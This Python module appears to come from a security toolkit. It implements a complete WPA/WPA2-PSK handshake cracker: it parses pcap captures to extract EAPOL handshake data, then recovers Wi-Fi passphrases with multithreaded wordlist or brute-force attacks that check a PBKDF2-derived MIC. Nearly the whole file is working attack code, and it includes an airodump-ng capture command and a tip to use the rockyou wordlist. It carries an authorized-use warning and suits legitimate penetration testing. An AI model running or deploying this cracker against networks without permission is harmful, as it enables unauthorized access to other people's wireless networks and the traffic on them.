"""WPA/WPA2-PSK handshake cracker.

Upload a monitor-mode .cap/.pcap capture containing the 4-way EAPOL handshake
(and preferably a beacon so the SSID is auto-detected). The tool:

  * parses the capture in pure Python (pcap -> 802.11 -> EAPOL-Key),
  * extracts SSID, AP/client MACs, ANonce/SNonce and the authenticated M2
    (supplicant) MIC,
  * cracks the passphrase with PBKDF2-HMAC-SHA1 (4096 iters) + PTK/MIC check,
  * runs fully multithreaded with live progress / attempted-password feed.

Two attack modes (same as the hash cracker):
  wordlist   - stream a saved wordlist from the Wordlists tab
  brute      - character-set brute force (lower/upper/digits/symbols/custom)
               with length range + optional candidate cap

Authorized use only: only crack networks you own or have permission to test.
"""
import hashlib
import hmac
import itertools
import random
import re
import struct
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

from .base import build_charset, safe_int

MAX_CAP = 500_000_000

MIC_OFFSET = 77  # body offset of the MIC field (see _parse_eapol layout)
MIC_IN_FRAME = 81  # MIC offset within the full EAPOL frame (4-byte header + 77)
# EAPOL-Key Key Information bits (field is big-endian; 802.11 / hostapd wpa.h)
KINFO_PAIRWISE = 0x0008
KINFO_INSTALL = 0x0040
KINFO_ACK = 0x0080
KINFO_MIC = 0x0100
KINFO_SECURE = 0x0200


# ------------------------------------------------------------------ pcap
def _read_pcap(path, max_bytes=50_000_000):
    """Return (endian, linktype, list_of_payloads) or None."""
    try:
        data = Path(path).read_bytes()
    except OSError:
        return None
    if len(data) < 24:
        return None
    data = data[:max_bytes]
    magic = data[:4]
    if magic in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1"):
        endian = "<"
    elif magic in (b"\xa1\xb2\xc3\xd4", b"\xa1\xb2\x3c\x4d"):
        endian = ">"
    else:
        return None
    linktype = struct.unpack(endian + "I", data[20:24])[0]
    payloads = []
    off = 24
    n = len(data)
    while off + 16 <= n:
        incl = struct.unpack(endian + "I", data[off + 8:off + 12])[0]
        start = off + 16
        end = start + incl
        if end > n:
            break
        payloads.append(data[start:end])
        off = end
        if len(payloads) > 20000:
            break
    return endian, linktype, payloads


def _skip_link_header(payload, linktype):
    """Return (buf, off) where `off` points at an 802.11 frame or an EAPOL
    frame (linktypes that carry Ethernet). Returns None when irrelevant."""
    if linktype == 127:  # radiotap
        if len(payload) < 4:
            return None
        hlen = struct.unpack("<H", payload[2:4])[0]
        if hlen < 4 or hlen + 24 > len(payload):
            return None
        return payload, hlen
    if linktype == 105:  # raw 802.11
        return payload, 0
    if linktype in (1, 113):  # ethernet / linux cooked: EAPOL directly
        if linktype == 1:
            if len(payload) < 14:
                return None
            if payload[12:14] != b"\x88\x8e":
                return None
            sender = payload[6:12]
            return (b"\x88\x8e", payload, sender)
        if len(payload) < 16:
            return None
        if payload[14:16] != b"\x88\x8e":
            return None
        sender = payload[6:12]
        return (b"\x88\x8e", payload, sender)
    return None


def _parse_80211(buf, off):
    """Extract (sender_mac, eapol_bytes_offset) from a data frame, or None."""
    if len(buf) < off + 24:
        return None
    fc = struct.unpack("<H", buf[off:off + 2])[0]
    ftype = (fc >> 2) & 0x3
    subtype = (fc >> 4) & 0xF
    if ftype != 2:  # data frame only
        return None
    to_ds = (fc >> 8) & 1
    from_ds = (fc >> 9) & 1
    hlen = 24
    if to_ds and from_ds:
        hlen += 6  # addr4 (WDS)
    if subtype & 0x8:
        hlen += 2  # QoS control
    llc = off + hlen
    if len(buf) < llc + 8:
        return None
    if buf[llc:llc + 3] != b"\xaa\xaa\x03":  # LLC/SNAP
        return None
    ethertype = struct.unpack(">H", buf[llc + 6:llc + 8])[0]
    if ethertype != 0x888e:
        return None
    sender = buf[off + 10:off + 16]  # addr2 = transmitter
    return sender, llc + 8


def _parse_eapol(buf, off):
    if len(buf) < off + 4:
        return None
    v, t = buf[off], buf[off + 1]
    ln = struct.unpack(">H", buf[off + 2:off + 4])[0]
    if t != 3:  # EAPOL-Key only (type 3 per IEEE 802.1X)
        return None
    body = buf[off + 4:off + 4 + ln]
    if len(body) < MIC_OFFSET + 18:  # MIC(16) + key data length(2)
        return None
    desc = body[0]
    if desc not in (2, 0xFE):  # RSN (WPA2) or WPA (TKIP)
        return None
    key_info = struct.unpack(">H", body[1:3])[0]
    return {
        "body": body,
        "eapol": buf[off:off + 4 + ln],  # full frame incl. 4-byte EAPOL header (MIC spans it)
        "nonce": body[13:45],
        "mic": body[MIC_OFFSET:MIC_OFFSET + 16],
        "keyver": key_info & 0x0007,  # 1 = HMAC-MD5 (TKIP), 2 = HMAC-SHA1 (CCMP)
        "pairwise": bool(key_info & KINFO_PAIRWISE),
        "ack": bool(key_info & KINFO_ACK),
        "mic_set": bool(key_info & KINFO_MIC),
        "secure": bool(key_info & KINFO_SECURE),
        "key_info": key_info,
    }


def _beacon_ssid(buf, off):
    """Read the SSID from a beacon / probe-response / probe-request frame, or None."""
    if len(buf) < off + 36:
        return None
    fc = struct.unpack("<H", buf[off:off + 2])[0]
    ftype = (fc >> 2) & 0x3
    subtype = (fc >> 4) & 0xF
    if ftype != 0 or subtype not in (8, 5, 4):  # beacon/probe-resp/probe-req
        return None
    body = buf[off + 24:]  # management frames have a plain 24-byte header
    if subtype in (8, 5):
        if len(body) < 12:
            return None
        body = body[12:]  # timestamp(8) + interval(2) + capability(2)
    else:
        if len(body) < 2:
            return None
        body = body[2:]  # capability(2)
    i = 0
    while i + 2 <= len(body):
        tid, tlen = body[i], body[i + 1]
        if tid == 0:  # SSID
            val = body[i + 2:i + 2 + tlen]
            if tlen > 0 and tlen <= 32:
                return val
            return None
        i += 2 + tlen
    return None


def _macs(ap, client):
    return ":".join(f"{b:02x}" for b in ap) + " / " + ":".join(f"{b:02x}" for b in client)


def inspect(path):
    """Parse a .cap and return handshake info (used by upload + run)."""
    res = {"ssid": "", "ap": "", "client": "", "messages": 0,
           "ready": False, "note": ""}
    parsed = _read_pcap(path)
    if not parsed:
        res["note"] = "Not a valid pcap file."
        return res
    _endian, linktype, payloads = parsed

    m1 = {}  # ap_mac -> body (anonce)
    m3 = {}  # ap_mac -> body
    m2 = {}  # client_mac -> body
    ssids = []
    ctxs = []

    for payload in payloads:
        lh = _skip_link_header(payload, linktype)
        if lh is None:
            continue
        if isinstance(lh, tuple) and lh and lh[0] == b"\x88\x8e":
            _tag, buf, sender = lh
            msg = _parse_eapol(buf, 0)
            if not msg:
                continue
            res["messages"] += 1
            if msg["pairwise"] and msg["ack"] and not msg["mic_set"]:
                m1.setdefault(sender, msg)
            elif msg["pairwise"] and msg["mic_set"] and msg["ack"]:
                m3.setdefault(sender, msg)
            elif msg["pairwise"] and msg["mic_set"] and not msg["ack"] and not msg["secure"]:
                m2.setdefault(sender, msg)
            continue
        buf, off = lh
        ssid = _beacon_ssid(buf, off)
        if ssid:
            ssids.append(ssid)
            continue
        got = _parse_80211(buf, off)
        if not got:
            continue
        sender, eoff = got
        msg = _parse_eapol(buf, eoff)
        if not msg:
            continue
        res["messages"] += 1
        if msg["pairwise"] and msg["ack"] and not msg["mic_set"]:
            m1.setdefault(sender, msg)
        elif msg["pairwise"] and msg["mic_set"] and msg["ack"]:
            m3.setdefault(sender, msg)
        elif msg["pairwise"] and msg["mic_set"] and not msg["ack"] and not msg["secure"]:
            m2.setdefault(sender, msg)

    # pair M1+M2 or M3+M2
    for client, m2msg in m2.items():
        for ap, m1msg in m1.items():
            ctxs.append((ap, client, m1msg["nonce"], m2msg["nonce"], m2msg["eapol"], m2msg["keyver"]))
        for ap, m3msg in m3.items():
            ctxs.append((ap, client, m3msg["nonce"], m2msg["nonce"], m2msg["eapol"], m2msg["keyver"]))

    seen = set()
    unique = []
    for c in ctxs:
        ap, cl, an, sn, body, keyver = c
        key = (ap, cl, an, sn)
        if key in seen:
            continue
        seen.add(key)
        unique.append(c)

    if unique:
        ap, cl, _an, _sn, _b, _kv = unique[0]
        res["ap"] = ":".join(f"{b:02x}" for b in ap)
        res["client"] = ":".join(f"{b:02x}" for b in cl)
        res["ready"] = True
        res["ctxs"] = unique
        res["note"] = f"Valid handshake: AP {res['ap']} <-> client {res['client']}."
    else:
        res["note"] = ("No complete 4-way handshake found (need M1+M2 or M3+M2). "
                       "Capture with a monitor-mode NIC: sudo airodump-ng --bssid <AP> -w out -c <ch> wlan0mon")

    if ssids:
        # prefer the most common non-empty ssid
        from collections import Counter
        c = Counter(ssids)
        best = max(c.items(), key=lambda kv: (kv[1], -kv[0][0]))[0]
        res["ssid"] = best.decode("utf-8", "replace")
    return res


# ------------------------------------------------------------------ crypto
def _prf512(key, label, data):
    out = b""
    for i in range(4):
        out += hmac.new(key, label + b"\x00" + data + bytes([i]),
                        hashlib.sha1).digest()
    return out[:64]


def _make_ctx(ap, client, anonce, snonce, eapol_frame, ssid_bytes, keyver=2):
    zm = bytearray(eapol_frame)
    zm[MIC_IN_FRAME:MIC_IN_FRAME + 16] = b"\x00" * 16
    return {
        "ssid": ssid_bytes,
        "addr": min(ap, client) + max(ap, client),
        "anonce": anonce,
        "snonce": snonce,
        "zm": bytes(zm),
        "keyver": keyver,
        "expected": eapol_frame[MIC_IN_FRAME:MIC_IN_FRAME + 16],
    }


def _check_password(pw, ctx):
    pmk = hashlib.pbkdf2_hmac("sha1", pw.encode("utf-8", "replace"),
                              ctx["ssid"], 4096, 32)
    ptk = _prf512(pmk, b"Pairwise key expansion",
                  ctx["addr"] + ctx["anonce"] + ctx["snonce"])
    if ctx.get("keyver") == 1:
        mic = hmac.new(ptk[:16], ctx["zm"], hashlib.md5).digest()[:16]
    else:
        mic = hmac.new(ptk[:16], ctx["zm"], hashlib.sha1).digest()[:16]
    return mic == ctx["expected"]


# ------------------------------------------------------------------ crack
def _gen_brute(charset, min_len, max_len, cap):
    count = 0
    for n in range(min_len, max_len + 1):
        for combo in itertools.product(charset, repeat=n):
            if cap and count >= cap:
                return
            count += 1
            yield "".join(combo)


def _gen_wordlist(path):
    with open(path, "r", encoding="utf-8", errors="ignore") as fh:
        for line in fh:
            pw = line.strip("\r\n").strip()
            if pw:
                yield pw


def _stream_words(jid, job, tasks, cfg, params, gen, total, label):
    """Stream candidates into a thread pool; memory stays bounded regardless
    of how large the wordlist/space is. Logs attempts (throttled) + progress."""
    import concurrent.futures

    ctx = _make_ctx(cfg["ap"], cfg["client"], cfg["anonce"], cfg["snonce"],
                    cfg["m2_eapol"], cfg["ssid_bytes"], cfg.get("keyver", 2))
    workers = max(1, min(cfg.get("workers", 8), 16))
    show_attempts = bool(params.get("show_attempts"))

    started = time.time()
    tried = 0
    last_progress = 0.0
    last_attempt = 0.0
    found = None
    hit = [False]

    def worker(pw):
        if _check_password(pw, ctx):
            hit[0] = True
            return pw
        return None

    it = iter(gen)
    with ThreadPoolExecutor(max_workers=workers) as ex:
        pending = {}
        while not hit[0]:
            if job.get("cancel"):
                tasks.log(jid, "\n[!] Cracking stopped by user.\n")
                break
            while len(pending) < workers * 2:
                try:
                    pw = next(it)
                except StopIteration:
                    break
                pending[ex.submit(worker, pw)] = pw
            if not pending:
                break
            done, _ = concurrent.futures.wait(pending, return_when=concurrent.futures.FIRST_COMPLETED)
            for fut in done:
                pw = pending.pop(fut)
                tried += 1
                try:
                    fut.result()
                except Exception:  # noqa
                    pass
                if hit[0]:
                    found = pw
                    break
                now = time.time()
                if show_attempts and now - last_attempt >= 0.3:
                    tasks.log(jid, f"[*] trying '{pw}'\n")
                    last_attempt = now
                if now - last_progress >= 2.0:
                    rate = tried / (now - started) if now > started else 0.0
                    if total:
                        eta = (total - tried) / rate if rate > 0 else 0.0
                        tasks.log(jid, f"[*] ... {tried:,} / {total:,} tried "
                                       f"({tried / total * 100:.2f}%, {rate:,.0f}/s, "
                                       f"ETA ~{_fmt_dur(eta)})\n")
                    else:
                        tasks.log(jid, f"[*] ... {tried:,} tried ({rate:,.0f}/s)\n")
                    last_progress = now
            if found:
                break
    return found, tried, time.time() - started


def _fmt_dur(sec):
    sec = max(0, int(sec))
    h, r = divmod(sec, 3600)
    m, s = divmod(r, 60)
    if h:
        return f"{h}h{m:02d}m"
    if m:
        return f"{m}m{s:02d}s"
    return f"{s}s"


# ------------------------------------------------------------------ entry
def run(jid, job, tasks, params):
    tasks.log(jid, "\n" + "=" * 60 + "\n"
                   "  WPA/WPA2-PSK HANDSHAKE CRACKER\n"
                   "=" * 60 + "\n")
    tasks.log(jid, "[!] AUTHORIZED USE ONLY - crack only networks you own "
                   "or have written permission to test.\n")

    hs_path = _handshake_path(params.get("handshake_id"))
    if not hs_path:
        tasks.log(jid, "[!] Upload a .cap/.pcap handshake file first (button "
                       "in the tool form).\n")
        return
    info = inspect(hs_path)
    if not info["ready"]:
        tasks.log(jid, f"[!] {info['note']}\n")
        return

    ssid = str(params.get("ssid") or "").strip()
    if not ssid and info.get("ssid"):
        ssid = info["ssid"]
    if not ssid:
        tasks.log(jid, "[!] Could not auto-detect the network name (SSID). "
                       "Type it in the 'SSID' field (it is case-sensitive).\n")
        return
    ssid_bytes = ssid.encode("utf-8", "replace")[:32]
    workers = safe_int(params.get("workers"), 8, 1, 16)

    mode = str(params.get("mode") or "wordlist").lower()
    if mode not in ("wordlist", "brute"):
        tasks.log(jid, "[!] Unknown attack mode.\n")
        return

    tasks.log(jid, f"[*] Network : {ssid}\n")
    tasks.log(jid, f"[*] AP      : {info['ap']}\n")
    tasks.log(jid, f"[*] Client  : {info['client']}\n")
    tasks.log(jid, f"[*] Method  : WPA-PBKDF2 (4096 rounds SHA1) -> PTK -> MIC verify\n")

    ctxs = info.get("ctxs") or []
    if not ctxs:
        tasks.log(jid, "[!] No crackable handshake pair (need M1+M2 or M3+M2).\n")
        return
    for i, (ap, cl, an, sn, body, keyver) in enumerate(ctxs):
        tasks.log(jid, f"[*] Handshake pair {i + 1}: {_macs(ap, cl)} "
                       f"(messages: M1/M3+M2)\n")

    # ------- wordlist -------
    if mode == "wordlist":
        wl_id = params.get("wordlist_id")
        from .base import best_password_wordlist
        wl_path = best_password_wordlist(wl_id)
        if not wl_path or not Path(wl_path).exists():
            tasks.log(jid, "[!] No wordlist selected. Pick one in the Wordlists "
                           "tab (or select it in the tool form).\n")
            return
        total = None
        try:
            from ..db import list_wordlists
            for w in list_wordlists():
                if str(w["id"]) == str(wl_id):
                    total = w.get("rows")
        except Exception:  # noqa
            total = None
        tasks.log(jid, f"[*] Wordlist: {Path(wl_path).name}"
                       + (f" ({total:,} lines)" if total else "") + "\n")
        tasks.log(jid, "[*] Cracking... (a real WPA passphrase is 8-63 chars)\n")
        total_tried = 0
        for i, (ap, cl, an, sn, body, keyver) in enumerate(ctxs):
            if job.get("cancel"):
                break
            cfg = {"ap": ap, "client": cl, "anonce": an, "snonce": sn,
                   "m2_eapol": body, "ssid_bytes": ssid_bytes,
                   "workers": workers, "keyver": keyver}
            tasks.log(jid, f"[*] --- pair {i + 1} ---\n")
            found, tried, dt = _stream_words(jid, job, tasks, cfg, params,
                                             _gen_wordlist(wl_path), total,
                                             "wordlist")
            total_tried += tried
            if found:
                _report(jid, tasks, ssid, found, tried, dt)
                return
        _giveup(jid, tasks, total_tried, mode, "wordlist")
        return

    # ------- brute -------
    charset = build_charset(params)
    if not charset:
        tasks.log(jid, "[!] Brute-force mode needs at least one character group "
                       "(lowercase, uppercase, digits, symbols or custom).\n")
        return
    min_len = safe_int(params.get("min_len"), 4, 1, 63)
    max_len = safe_int(params.get("max_len"), 8, 1, 63)
    if max_len < min_len:
        max_len = min_len
    total = sum(len(charset) ** n for n in range(min_len, max_len + 1))
    cap = safe_int(params.get("cap"), 0, 0, MAX_CAP)
    if cap and cap < total:
        total = cap
        label = f"capped at {cap:,}"
    else:
        cap = total
        label = "full space"
    tasks.log(jid, f"[*] Brute-force: charset '{charset}' "
                   f"(length {min_len}-{max_len}) = {total:,} candidates\n")
    if min_len < 8:
        tasks.log(jid, "[!] Note: real WPA passphrases must be 8-63 chars - "
                       "shorter ones only match lab/test networks.\n")
    if total > 50_000_000:
        tasks.log(jid, f"[!] This space is huge ({total:,}). At ~1,400 keys/s "
                       "this can take hours. Lower the max length or narrow "
                       "the character set for a demo.\n")
    tasks.log(jid, "[*] Cracking...\n")
    total_tried = 0
    for i, (ap, cl, an, sn, body, keyver) in enumerate(ctxs):
        if job.get("cancel"):
            break
        cfg = {"ap": ap, "client": cl, "anonce": an, "snonce": sn,
               "m2_eapol": body, "ssid_bytes": ssid_bytes,
               "workers": workers, "keyver": keyver}
        tasks.log(jid, f"[*] --- pair {i + 1} ---\n")
        found, tried, dt = _stream_words(jid, job, tasks, cfg, params,
                                         _gen_brute(charset, min_len, max_len, cap),
                                         total, "brute")
        total_tried += tried
        if found:
            _report(jid, tasks, ssid, found, tried, dt)
            return
    _giveup(jid, tasks, total_tried, mode, label)


def _report(jid, tasks, ssid, pw, tried, dt):
    tasks.log(jid, "\n" + "=" * 56 + "\n")
    tasks.log(jid, f"[+] CRACKED! The WiFi password for '{ssid}' is:\n")
    tasks.log(jid, f"\n    >>> {pw} <<<\n\n")
    tasks.log(jid, f"[+] Found after {tried:,} candidates in {dt:.1f}s "
                   f"({tried / dt:,.0f} keys/s).\n")
    tasks.log(jid, "=" * 56 + "\n")
    tasks.step(jid, f"WiFi password cracked: {pw}")


def _giveup(jid, tasks, tried, mode, label):
    tasks.log(jid, "\n" + "=" * 56 + "\n")
    tasks.log(jid, f"[-] Password not found after {tried:,} candidates.\n")
    if mode == "wordlist":
        tasks.log(jid, "    Try a bigger wordlist (rockyou), or switch to "
                       "brute-force with a small character set.\n")
    else:
        tasks.log(jid, f"    {label} exhausted. Extend max length / widen the "
                       "character set and retry.\n")
    tasks.log(jid, "    Tip: if you expect a common password, check it is in "
                   "your wordlist (Previews tab).\n")
    tasks.log(jid, "=" * 56 + "\n")
    tasks.step(jid, "Not cracked - try a bigger wordlist or longer brute space.")


def _handshake_path(hid):
    from .. import config
    name = str(hid or "")
    if not name or not re.fullmatch(r"[A-Za-z0-9_.-]+", name):
        return None
    p = config.UPLOAD_DIR / name
    return p if p.exists() else None


def available():
    return True
